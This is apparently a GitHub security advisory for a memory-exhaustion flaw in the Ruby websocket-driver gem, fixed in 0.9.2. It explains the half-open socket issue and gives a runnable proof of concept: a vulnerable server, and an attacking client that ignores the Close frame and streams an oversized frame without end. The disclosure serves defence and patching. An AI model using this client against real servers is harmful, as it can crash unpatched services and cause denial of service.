---
id: "ghsa-xr87-hm5c-qpwp"
title: "GHSA-xr87-hm5c-qpwp: websocket-driver: Memory exhaustion triggered by client continuing to send message data after the server sent a Close frame"
aliases:
  - "GHSA-xr87-hm5c-qpwp"
  - "CVE-2026-144294"
order: 79738795
ghsa:
  id: "GHSA-xr87-hm5c-qpwp"
  severity: "HIGH"
  published: "2026-12-04T22:05:10Z"
  modified: "2026-12-04T22:05:10Z"
  ecosystems:
    - "RubyGems"
  packages:
    - "websocket-driver"
  cwes:
    - "CWE-770"
---

# GHSA-xr87-hm5c-qpwp: websocket-driver: Memory exhaustion triggered by client continuing to send message data after the server sent a Close frame

| Field | Value |
| --- | --- |
| Advisory | GHSA-xr87-hm5c-qpwp |
| Aliases | CVE-2026-144294 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-770](https://cwe.mitre.org/data/definitions/770.html) |
| Published | 2026-12-04T22:05:10Z |
| Modified | 2026-12-04T22:05:10Z |
| Reviewed by GitHub | 2026-12-04T22:05:10Z |
| Published by NVD | 2026-12-03T18:17:26Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| RubyGems | websocket-driver | introduced 0, fixed 0.9.2 |  |

## Details

##### Summary

A WebSocket server built using `websocket-driver` can be made to buffer data from the client beyond the limit set by `max_length`, if it attempts to close the socket but the client ignores this request and continues to send data on a half-open socket.

##### Details

When a `websocket-driver` instance calls `close()`, this has the effect of sending a WebSocket Close frame to the other peer. The peer should respond with its own Close frame and then both parties should close the connection.

If the client ignores the Close frame, and instead continues to send message data, the server will continue to process this data (as it is listening for the client's Close response). However, it does not validate messages as it normally would and fails to reject messages that exceed `max_length`. This happens even if the server closes the TCP socket, as the client can take advantage of TCP's half-open behaviour to keep sending data.

The client can abuse this to make the server buffer an indefinite volume of data, ignoring the `max_length` setting, until it runs out of memory and crashes.

This was caused by the driver not enforcing validating on incoming messages. It has been mitigated by making the `close()` method put the parser in a state where `max_length` will still be enforced, and a too-large message will result in it failing the connection.


##### Proof of concept

Given a server configured as follows, which responds to an incoming message by invoking `driver.close()`:

```rb
require 'bundler/setup'
require 'eventmachine'
require 'websocket/driver'
require 'permessage_deflate'

module Connection
  def initialize
    @driver = WebSocket::Driver.server(self, :allow_drafts => true)
    @driver.add_extension(PermessageDeflate)

    @driver.on(:connect) { |e| @driver.start if WebSocket::Driver.websocket? @driver.env }
    @driver.on(:message) { |e| @driver.close }
    @driver.on(:close)   { |e| close_connection_after_writing }
  end

  def receive_data(data)
    @driver.parse(data)
  end

  def write(data)
    send_data(data)
  end
end

EM.run {
  EM.start_server('127.0.0.1', 5077, Connection)
}
```

A client may connect to this server, send a WebSocket handshake, followed by a simple message, triggering the server's `close()` call. After this, it ignores the server's request to close the socket and instead initiates the sending of a very large message, beyond the size limit normally allowed by the server.

```rb
require 'bundler/setup'
require 'eventmachine'
require 'websocket/driver'
require 'permessage_deflate'

module Connection
  def connection_completed
    send_data(
      "GET / HTTP/1.1\r\n" +
      "Host: 127.0.0.1\r\n" +
      "Connection: Upgrade\r\n" +
      "Upgrade: websocket\r\n" +
      "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n" +
      "Sec-WebSocket-Version: 13\r\n" +
      "\r\n"
    )

    @stage = 0
  end

  def receive_data(data)
    case @stage

    when 0 then
      # masked text frame, FIN = 1, payload 'a' -> server replies with a Close frame
      send_data([0x81, 0x81, 0, 0, 0, 0, 0x61].pack('C*'))
      @stage = 1

    when 1 then
      # ignore Close frame
      # masked binary frame, FIN = 1, 64-bit payload length = 2^53 - 1
      send_data([0x82, 0xff, 0x00, 0x1f, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0, 0, 0, 0].pack('C*'))
      @stage = 2

      EM.add_periodic_timer(0.1) do
        chunk = "\x00" * (1 << 20)
        send_data(chunk)
      end
    end
  end
end

EM.run {
  uri = URI.parse('http://127.0.0.1:5077/')
  EM.connect(uri.host, uri.port, Connection)
}
```

When this client connects, the server's memory use will grow indefinitely. After patching, the server rejects the large message and its memory use remains stable.


##### Impact

After a server calls `driver.close()`, an unauthenticated client that ignores the Close frame can make the server buffer unlimited data until it runs out of memory.

## References

- WEB: <https://github.com/faye/websocket-driver-ruby/security/advisories/GHSA-xr87-hm5c-qpwp>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-144294>
- WEB: <https://github.com/faye/websocket-driver-ruby/commit/58328fb0c78b733060a59f8d02bbd9b4210b26e3>
- PACKAGE: <https://github.com/faye/websocket-driver-ruby>
- WEB: <https://github.com/faye/websocket-driver-ruby/releases/tag/0.9.2>
